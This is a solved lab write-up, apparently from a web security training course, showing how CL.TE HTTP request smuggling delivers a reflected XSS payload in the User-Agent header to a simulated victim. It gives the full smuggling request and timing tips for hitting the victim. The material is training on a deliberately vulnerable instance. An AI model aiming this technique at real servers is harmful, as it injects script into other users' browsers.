# Lab: Delivering reflected XSS

- **Lab Name:** Delivering reflected XSS
- **Vulnerability Type:** Request Smuggling
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0ac6004d048f5d6e801a031a00ea009d.web-security-academy.net
- **Endpoint:** `POST /` (blog app home page)

## Solution

CL.TE smuggle (official solution):

```
POST / HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded
Content-Length: 154
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

The smuggled request's body is only 3 bytes (`x=1`) but its Content-Length is 5, so it stays incomplete. The victim's next request completes it and receives the blog-post page — whose comment form reflects the User-Agent in a hidden input — so `alert(1)` fires in the victim's browser. The attack was sent with NO follow-up request on the same connection (a follow-up would complete the smuggle with my own bytes), then normal POSTs were made to trigger the victim to browse; repeated a few times until the banner flipped.

## Practical Explanation

The blog post page reflects the request's User-Agent inside the comment form's hidden input, so a request with a script in its User-Agent returns an XSS page. Request smuggling lets me plant such a request in the back-end's queue: the victim's own request completes it, so the victim's browser receives and renders the XSS page.

## Lessons Learned

- For victim-targeted smuggles, do NOT send a follow-up on the attack connection — the follow-up would complete the smuggled request with MY bytes instead of the victim's.
- The victim browses every few POSTs: trigger them with normal POSTs between attempts and repeat the attack a few times.
